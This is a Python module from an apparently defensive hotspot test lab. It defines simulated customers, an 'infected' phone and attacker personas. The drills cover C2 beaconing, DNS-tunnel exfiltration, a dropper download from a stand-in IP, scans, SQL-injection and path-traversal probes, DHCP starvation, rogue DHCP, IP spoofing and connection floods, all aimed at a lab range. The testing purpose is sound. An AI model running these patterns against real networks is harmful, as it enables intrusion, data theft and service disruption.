"""
Personas: what a device does once it is on the Wi-Fi.

kind "user"     — paying customers with different habits (the load).
kind "infected" — a customer whose phone has malware: normal use plus bad background traffic.
kind "attacker" — someone deliberately attacking the hotspot or its customers.

Every malicious behaviour here is a *drill*: it produces the network pattern EasyHotSpot Shield is
built to catch (scans, beacons, spam connections, stratum handshakes …) against the lab's own fake
internet (198.18.0.0/15, a range that is never routed on the real internet) or against the box
itself.  No exploit code, no real malware, nothing that harms a real customer.
"""
import asyncio
import os
import random
import string
import time

from . import dhcp
from .device import Abort
from .net import HTTPError, resolve, tcp_probe, udp_send

PERSONAS = {}


def persona(key, label, kind, icon, access, describe, expect=""):
    def deco(fn):
        PERSONAS[key] = {"key": key, "label": label, "kind": kind, "icon": icon, "access": access,
                         "describe": describe, "expect": expect, "run": fn}
        return fn
    return deco


async def _session_end(dev):
    lo, hi = dev.engine.session_range
    return time.monotonic() + dev.rng.uniform(lo, hi)


async def _still_online(dev, every=45):
    """Phones refresh the portal status / connectivity now and then; notice a kick or block."""
    if dev.rng.random() < 0.5:
        ok = await dev.status_check()
        if ok is False:
            st, _ = await dev.probe()
            if st == "captive":
                dev.log("session ended by the hotspot (back on the portal)", "warn")
                dev.engine.count("kicked")
                return False
    return True


async def fetch(dev, url, keep=False, timeout=30, metric=None):
    try:
        r = await dev.http.get(url, timeout=timeout, keep_body=keep, on_chunk=dev.on_bytes)
    except HTTPError as e:
        dev.engine.count(f"http_err:{e.stage}")
        if e.stage in ("connect", "response") and dev.engine.is_ip_blocked(dev):
            dev.mark_blocked("traffic dropped")
        return None
    if metric:
        dev.engine.observe(metric, r.ttfb_ms)
    if r.status in (301, 302) and "/portal" in r.location:
        dev.engine.count("redirected_while_online")
    return r


def mbps(r):
    return (r.bytes * 8 / 1e6) / max(0.001, (r.total_ms - r.ttfb_ms) / 1000) if r and r.bytes else 0


# ======================================================================= customers
@persona("browser", "Casual browser", "user", "🌐", "voucher",
         "Opens a page every 10–40 s: news, social, search. The typical customer.")
async def browser(dev):
    end = await _session_end(dev)
    while time.monotonic() < end:
        await fetch(dev, dev.site(f"/page?kb={dev.rng.randint(40, 400)}"), metric="page_ttfb_ms")
        for _ in range(dev.rng.randint(2, 6)):           # images / scripts of the page
            await fetch(dev, dev.site(f"/bytes?n={dev.rng.randint(5_000, 120_000)}"))
        if not await _still_online(dev):
            return
        await dev.sleep(10, 40)
    await dev.leave(logout=dev.rng.random() < 0.3)


@persona("social", "Social media scroller", "user", "📱", "voucher",
         "Endless feed: many small images and short clips, bursts every few seconds.")
async def social(dev):
    end = await _session_end(dev)
    while time.monotonic() < end:
        for _ in range(dev.rng.randint(3, 10)):
            await fetch(dev, dev.site(f"/bytes?n={dev.rng.randint(20_000, 400_000)}"), metric="page_ttfb_ms")
        if dev.rng.random() < 0.3:
            r = await fetch(dev, dev.site(f"/bytes?n={dev.rng.randint(1_000_000, 3_000_000)}"))
            if r:
                dev.engine.observe("clip_mbps", mbps(r))
        await dev.sleep(2, 8)
        if dev.rng.random() < 0.05 and not await _still_online(dev):
            return
    await dev.leave()


@persona("streamer", "Video streamer", "user", "🎬", "voucher",
         "Watches video: a 1–2 MB segment every few seconds. Shows whether the speed limits hold.")
async def streamer(dev):
    end = await _session_end(dev)
    seg = 0
    while time.monotonic() < end:
        size = dev.rng.randint(1_000_000, 2_000_000)
        r = await fetch(dev, dev.site(f"/bytes?n={size}&seg={seg}"), timeout=60)
        if r:
            m = mbps(r)
            dev.engine.observe("stream_mbps", m)
            dev.engine.shaping_sample(dev, m)
        seg += 1
        await dev.sleep(1, 4)
        if seg % 20 == 0 and not await _still_online(dev):
            return
    await dev.leave()


@persona("downloader", "Big downloader", "user", "⬇️", "voucher",
         "Pulls large files back to back — the customer who fills the link.")
async def downloader(dev):
    end = await _session_end(dev)
    while time.monotonic() < end:
        r = await fetch(dev, dev.site(f"/bytes?n={dev.rng.randint(10, 40) * 1_000_000}"), timeout=300)
        if r:
            m = mbps(r)
            dev.engine.observe("download_mbps", m)
            dev.engine.shaping_sample(dev, m)
        await dev.sleep(1, 5)
    await dev.leave()


@persona("gamer", "Mobile gamer", "user", "🎮", "voucher",
         "Tiny requests many times a second; cares only about latency.")
async def gamer(dev):
    end = await _session_end(dev)
    while time.monotonic() < end:
        for _ in range(20):
            await fetch(dev, dev.site("/bytes?n=600"), metric="game_rtt_ms")
            await asyncio.sleep(dev.rng.uniform(0.1, 0.4))
        await dev.sleep(1, 3)
    await dev.leave()


@persona("idler", "Idle phone", "user", "😴", "voucher",
         "Logs in then sits in a pocket: a notification check every minute or two.")
async def idler(dev):
    end = await _session_end(dev)
    while time.monotonic() < end:
        await fetch(dev, dev.site("/bytes?n=2000"))
        if not await _still_online(dev):
            return
        await dev.sleep(60, 150)
    await dev.leave()


@persona("buyer", "Mobile-money buyer", "user", "💳", "buy",
         "Has no voucher: picks a plan on the portal and pays (Sandbox gateway), then browses.")
async def buyer(dev):
    await browser(dev)


@persona("trial", "Free-trial user", "user", "🎁", "trial",
         "Uses the free trial (must be enabled) and leaves when it runs out.")
async def trial(dev):
    end = await _session_end(dev)
    while time.monotonic() < end:
        await fetch(dev, dev.site(f"/page?kb={dev.rng.randint(40, 200)}"), metric="page_ttfb_ms")
        if not await _still_online(dev, 30):
            return
        await dev.sleep(15, 30)
    await dev.leave()


@persona("typo", "Fat-finger", "user", "⌨️", "typo",
         "Mistypes the code once or twice before getting it right — must NOT be treated as an attack.")
async def typo(dev):
    await browser(dev)


@persona("roamer", "Roamer", "user", "🚶", "voucher",
         "Walks out of range and back: new DHCP lease, should be let straight back in (auto-login).")
async def roamer(dev):
    end = await _session_end(dev)
    hops = 0
    while time.monotonic() < end and hops < 3:
        await fetch(dev, dev.site("/page?kb=80"), metric="page_ttfb_ms")
        await dev.sleep(20, 60)
        from . import dhcp as _d
        await _d.release(dev.ns, dev.mac, dev.lease)
        t0 = time.monotonic()
        await dev.sleep(5, 15)
        old = dev.ip
        try:
            dev.lease, _ = await _d.acquire(dev.ns, dev.mac, hostname=dev.hostname, tries=dev.engine.dhcp_tries,
                                            timeout=dev.engine.dhcp_timeout)
        except _d.DHCPError:
            dev.fail("DHCP: no address when coming back")
        from .netns import ip as ipcmd
        if dev.lease.ip != old:
            await ipcmd(batch=[f"addr flush dev eth0", f"addr add {dev.lease.ip}/{dev.lease.prefix} dev eth0",
                               f"route replace default via {dev.lease.router}"], ns=dev.ns.name, check=False)
            dev.ip = dev.lease.ip
            dev.engine.register_ip(dev)
        st, _ = await dev.probe()
        if st == "captive":
            page = await dev.portal_page()
            if page.status in (301, 302):
                dev.engine.count("roam_auto_login")
            else:
                await dev.login(dev.code)
                dev.engine.count("roam_relogin")
            await dev.wait_online(after="roaming")
        dev.engine.observe("roam_ms", (time.monotonic() - t0) * 1000)
        dev.log(f"roamed {old} → {dev.ip} and is back online")
        hops += 1
    await dev.leave()


@persona("sharer", "Code sharer", "user", "👨‍👩‍👧", "shared",
         "Shares one code with friends: tests the plan's 'devices per code' limit.",
         "Extra devices beyond the plan limit are refused with a clear message.")
async def sharer(dev):
    await browser(dev)


# ======================================================================= infected
def _dga(rng):
    tld = rng.choice([".xyz", ".top", ".info", ".biz", ".online"])
    return "".join(rng.choice(string.ascii_lowercase + string.digits) for _ in range(rng.randint(12, 22))) + tld


async def _beacon(dev, n=6):
    t = dev.threat("c2", "Malware beaconing to a command server")
    c2 = dev.evil_ip()
    for _ in range(n):
        await fetch(dev, f"http://{c2}/c2/beacon?id={dev.mac.replace(':', '')}")
        await dev.sleep(4, 9)
    return t


async def _dga_burst(dev):
    dev.threat("dga", "Malware looking up random domains (DGA)")
    for _ in range(dev.rng.randint(15, 30)):
        await resolve(dev.ns, dev.http.dns, _dga(dev.rng), timeout=1.0)
        await asyncio.sleep(0.1)


async def _dns_tunnel(dev):
    dev.threat("dns-tunnel", "Data smuggled out inside DNS names")
    for i in range(35):
        chunk = ".".join(os.urandom(20).hex()[:40] for _ in range(3))
        await resolve(dev.ns, dev.http.dns, f"{chunk}.t{i}.exfil-lab.xyz", timeout=0.8)
        await asyncio.sleep(0.15)


async def _telnet_scan(dev):
    dev.threat("telnet-scan", "IoT-botnet style Telnet scanning")
    await asyncio.gather(*(tcp_probe(dev.ns, dev.evil_ip(), dev.rng.choice([23, 2323]), timeout=1.0)
                           for _ in range(40)))


async def _smb_worm(dev):
    dev.threat("smb-worm", "Worm spreading over SMB (port 445)")
    await asyncio.gather(*(tcp_probe(dev.ns, dev.evil_ip(), 445, timeout=1.0) for _ in range(30)))


async def _spam(dev):
    dev.threat("spam", "Spam bot sending mail directly (port 25)")
    for _ in range(3):
        await asyncio.gather(*(tcp_probe(dev.ns, dev.evil_ip(), 25, timeout=1.0, payload=b"EHLO lab\r\n")
                               for _ in range(12)))
        await asyncio.sleep(1)


async def _miner(dev):
    dev.threat("miner", "Crypto-miner talking to a mining pool")
    pool = dev.evil_ip()
    msg = b'{"id":1,"method":"mining.subscribe","params":["lab-drill/1.0"]}\n'
    for _ in range(3):
        await tcp_probe(dev.ns, pool, 3333, timeout=2.0, payload=msg)
        await dev.sleep(3, 6)


async def _dropper(dev):
    dev.threat("dropper", "Downloading a shell script from a raw IP (malware dropper)")
    ua = dev.http.ua
    dev.http.ua = "curl/8.5.0"
    try:
        await fetch(dev, f"http://{dev.evil_ip()}/bins/update.sh")
    finally:
        dev.http.ua = ua


async def _torrent(dev):
    dev.threat("torrent", "BitTorrent DHT traffic")
    for _ in range(10):
        await udp_send(dev.ns, dev.evil_ip(), 6881, b"d1:ad2:id20:" + os.urandom(20) + b"e1:q4:ping1:t2:aa1:y1:qe")
        await asyncio.sleep(0.2)


MALWARE = {"beacon": _beacon, "dga": _dga_burst, "dns-tunnel": _dns_tunnel, "telnet-scan": _telnet_scan,
           "smb-worm": _smb_worm, "spam": _spam, "miner": _miner, "dropper": _dropper, "torrent": _torrent}


@persona("infected", "Infected phone", "infected", "🦠", "voucher",
         "A real customer whose phone carries malware: browses normally, while in the background it "
         "beacons, spreads, mines or spams.",
         "Shield detects it, quarantines the device and shows the customer a clean-up notice.")
async def infected(dev):
    end = await _session_end(dev)
    kinds = dev.engine.malware_kinds or list(MALWARE)
    chosen = dev.rng.sample(kinds, k=min(len(kinds), dev.rng.randint(1, 3)))
    await dev.sleep(5, 20)
    for k in chosen:
        if time.monotonic() > end or dev.blocked:
            break
        await MALWARE[k](dev)
        await fetch(dev, dev.site(f"/page?kb={dev.rng.randint(40, 200)}"), metric="page_ttfb_ms")
        await dev.engine.check_blocked(dev)
        await dev.sleep(5, 15)
    while time.monotonic() < end and not dev.blocked:      # keeps trying while it can
        await fetch(dev, dev.site("/page?kb=60"))
        await dev.engine.check_blocked(dev)
        await dev.sleep(10, 20)
    await dev.leave()


# ======================================================================= attackers
@persona("voucher-guesser", "Voucher guesser", "attacker", "🎰", "none",
         "Types random codes at the portal hoping to hit a valid voucher.",
         "Paused after the configured number of wrong codes; event 'Voucher code guessing'.")
async def voucher_guesser(dev):
    st = await dev.captive()
    if st == "online":
        return await dev.leave()
    t = dev.threat("guessing", "Guessing voucher codes on the portal")
    tries = 0
    while tries < 40:
        code = "".join(dev.rng.choice("0123456789") for _ in range(8))
        msg = await dev.login(code, expect_ok=False)
        tries += 1
        if msg is True:
            dev.engine.count("guesser_success")
            dev.log("guessed a valid code!", "bad")
            break
        if "Too many" in str(msg) or "wait" in str(msg).lower():
            t["blocked"] = time.monotonic() - t["started"]
            t["note"] = f"paused after {tries} wrong codes"
            dev.mark_blocked(f"portal paused it after {tries} wrong codes")
            break
        await asyncio.sleep(dev.rng.uniform(0.2, 1.0))
    dev.engine.observe("guesses_before_pause", tries)
    await dev.leave()


@persona("gateway-scanner", "Port scanner", "attacker", "🔭", "none",
         "Scans the hotspot box itself for open ports (before logging in).",
         "Alert 'Client port-scanning the gateway'; only portal / DNS / DHCP ports answer.")
async def gateway_scanner(dev):
    t = dev.threat("scan", "Port-scanning the hotspot gateway")
    ports = list(range(1, 1025)) + [1433, 3306, 3389, 5432, 5900, 6379, 8000, 8080, 8728, 8729, 9090]
    dev.rng.shuffle(ports)
    open_ = []
    sem = asyncio.Semaphore(64)

    async def one(p):
        async with sem:
            if await tcp_probe(dev.ns, dev.gateway, p, timeout=0.8) == "open":
                open_.append(p)
    await asyncio.gather(*(one(p) for p in ports))
    t["note"] = "open: " + (", ".join(map(str, sorted(open_))) or "none")
    dev.engine.exposure(sorted(open_))
    dev.log(f"gateway scan done, open ports: {t['note'][6:]}", "attack")
    await dev.engine.check_blocked(dev, wait=20)
    await dev.leave()


@persona("web-attacker", "Portal attacker", "attacker", "💉", "none",
         "Throws SQL-injection / path-traversal / scanner probes at the captive portal.",
         "The portal answers 4xx and never 5xx; nothing leaks.")
async def web_attacker(dev):
    st = await dev.captive()
    t = dev.threat("web", "Injection and path-traversal probes against the portal")
    probes = ["/portal/?code=1'%20OR%20'1'='1", "/portal/../../etc/passwd", "/portal/status/?format=json%27",
              "/portal/qr/%3Cscript%3Ealert(1)%3C%2Fscript%3E.png", "/portal/pay/1%20UNION%20SELECT%201/",
              "/admin/", "/django-admin/", "/.env", "/api/v1/vouchers/", "/portal/buy/00000000-0000-0000-0000-000000000000/",
              "/wp-login.php", "/portal/?dst=javascript:alert(1)", "/static/../../../../etc/shadow"]
    ua = dev.http.ua
    dev.http.ua = "sqlmap/1.8 (https://sqlmap.org)"
    errors5 = 0
    leaks = 0
    for p in probes:
        try:
            r = await dev.http.get((getattr(dev, "portal", None) or f"http://{dev.gateway}") + p, timeout=10)
            if r.status >= 500:
                errors5 += 1
            if "root:x:0:0" in r.text or "SECRET_KEY" in r.text or "Traceback" in r.text:
                leaks += 1
        except HTTPError:
            pass
        await asyncio.sleep(0.2)
    dev.http.ua = ua
    t["note"] = f"{errors5} server errors, {leaks} leaks"
    if errors5 or leaks:
        dev.engine.finding("bad", "Portal mishandles hostile input",
                           f"{errors5} probe(s) caused a server error and {leaks} leaked internals.")
    dev.engine.count("web_probe_5xx", errors5)
    await dev.leave()


@persona("ssh-bruteforcer", "SSH brute-forcer", "attacker", "🔑", "voucher",
         "Hammers the box's SSH port from the hotspot side.",
         "SSH is not reachable from the hotspot at all (connection fails).")
async def ssh_bruteforcer(dev):
    await dev.get_online()
    t = dev.threat("ssh", "SSH brute force against the box from the hotspot")
    opened = 0
    for _ in range(30):
        if await tcp_probe(dev.ns, dev.gateway, 22, timeout=0.8, payload=b"SSH-2.0-libssh_0.9\r\n") == "open":
            opened += 1
        await asyncio.sleep(0.2)
    t["note"] = "SSH reachable from the hotspot!" if opened else "SSH not reachable from the hotspot"
    if opened:
        dev.engine.finding("bad", "SSH is reachable from the hotspot",
                           "Customers can connect to the box's SSH port. Restrict management to the LAN.")
    await dev.leave()


@persona("dhcp-starver", "DHCP starver", "attacker", "🕳️", "none",
         "Requests addresses with hundreds of fake MACs to empty the pool.",
         "The pool survives (rate limit / big pool) and real customers still get addresses.")
async def dhcp_starver(dev):
    t = dev.threat("starve", "DHCP starvation (fake MAC addresses)")
    n = dev.engine.starve_count
    from . import LAB_OUI
    leases, secs = await dhcp.starve(dev.ns, count=n, rate=40, server_timeout=0.4, oui=LAB_OUI)
    taken = len(leases)
    t["note"] = f"grabbed {taken} of {n} leases in {secs:.0f}s"
    dev.engine.starved(taken)
    dev.log(f"DHCP starvation: grabbed {taken}/{n} leases — giving them back", "attack")
    await dhcp.release_many(dev.ns, leases)
    await dev.leave()


@persona("rogue-dhcp", "Rogue DHCP server", "attacker", "🏴", "none",
         "Answers DHCP like a router would (harmless offers that match no request).",
         "Shield flags 'Rogue DHCP server' (and drops it in IPS mode).")
async def rogue_dhcp(dev):
    t = dev.threat("rogue-dhcp", "Rogue DHCP server on the hotspot")
    import socket
    s = dev.ns.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        s.setsockopt(socket.SOL_SOCKET, dhcp.SO_BINDTODEVICE, b"eth0")
        s.bind(("0.0.0.0", 67))
        loop = asyncio.get_running_loop()
        for _ in range(5):
            pkt = bytearray(dhcp.build(dhcp.DISCOVER, dev.rng.getrandbits(32), dhcp.random_mac("02:1a:b0")))
            pkt[0] = 2                                     # BOOTREPLY
            idx = pkt.index(b"\x35\x01\x01")
            pkt[idx + 2] = dhcp.OFFER
            await loop.sock_sendto(s, bytes(pkt), ("255.255.255.255", 68))
            await asyncio.sleep(1)
    except OSError as e:
        t["note"] = f"could not send: {e}"
    finally:
        s.close()
    await dev.engine.check_blocked(dev, wait=10)
    await dev.leave()


@persona("spoofer", "Session hijacker", "attacker", "🎭", "none",
         "Copies the IP address of another (lab) customer who is online, to ride on their paid session.",
         "Sessions are bound to the device's MAC, so the stolen IP gets no internet.")
async def spoofer(dev):
    victim = await dev.engine.pick_victim(dev)
    t = dev.threat("spoof", "Stealing an online customer's IP address")
    if not victim:
        t["note"] = "no online lab device to copy"
        return await dev.leave()
    from .netns import ip as ipcmd
    await ipcmd(batch=["addr flush dev eth0", f"addr add {victim.ip}/{getattr(victim.lease, 'prefix', 24)} dev eth0",
                       f"route replace default via {dev.gateway}"], ns=dev.ns.name, check=False)
    ok = False
    for _ in range(3):
        st, _ = await dev.probe()
        if st == "online":
            ok = True
            break
        await asyncio.sleep(1)
    t["note"] = f"copied {victim.ip} ({victim.name}): " + ("GOT INTERNET" if ok else "no internet")
    if ok:
        dev.engine.count("spoof_success")
        dev.engine.finding("bad", "Paid sessions can be hijacked by copying an IP address",
                           f"A device with another MAC took over {victim.ip} and got online. Turn on "
                           "'Bind sessions to the device MAC' (Hotspot settings).")
        dev.log(f"hijacked {victim.name}'s session at {victim.ip}!", "bad")
    else:
        t["blocked"] = time.monotonic() - t["started"]
        dev.engine.count("spoof_blocked")
        dev.log(f"tried to hijack {victim.ip}: no internet (session is bound to the MAC)", "shield")
    await ipcmd(batch=["addr flush dev eth0"], ns=dev.ns.name, check=False)
    dev.lease = None


@persona("flooder", "Connection flooder", "attacker", "🌊", "voucher",
         "Opens hundreds of connections at once (like a hacked phone in a DDoS).",
         "The per-client connection limit kicks in; other customers do not notice.")
async def flooder(dev):
    await dev.get_online()
    t = dev.threat("flood", "Connection flood from one client")
    import socket
    socks, refused = [], 0
    loop = asyncio.get_running_loop()
    target = dev.evil_ip()

    async def one():
        nonlocal refused
        s = dev.ns.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            await asyncio.wait_for(loop.sock_connect(s, (target, 80)), 3)
            socks.append(s)
        except (OSError, asyncio.TimeoutError):
            refused += 1
            s.close()
    await asyncio.gather(*(one() for _ in range(dev.engine.flood_conns)))
    t["note"] = f"{len(socks)} connections held, {refused} refused"
    t["refused"] = refused
    dev.engine.count("flood_refused", refused)
    if not refused:
        dev.engine.finding("warn", "No per-client connection limit",
                           f"One customer held {len(socks)} connections at once. Set a per-client connection "
                           "limit in Firewall → Protection so a hacked phone cannot exhaust the box.")
    await dev.sleep(10)
    for s in socks:
        s.close()
    await dev.leave()


def kinds():
    out = {"user": [], "infected": [], "attacker": []}
    for p in PERSONAS.values():
        out[p["kind"]].append({k: v for k, v in p.items() if k != "run"})
    return out
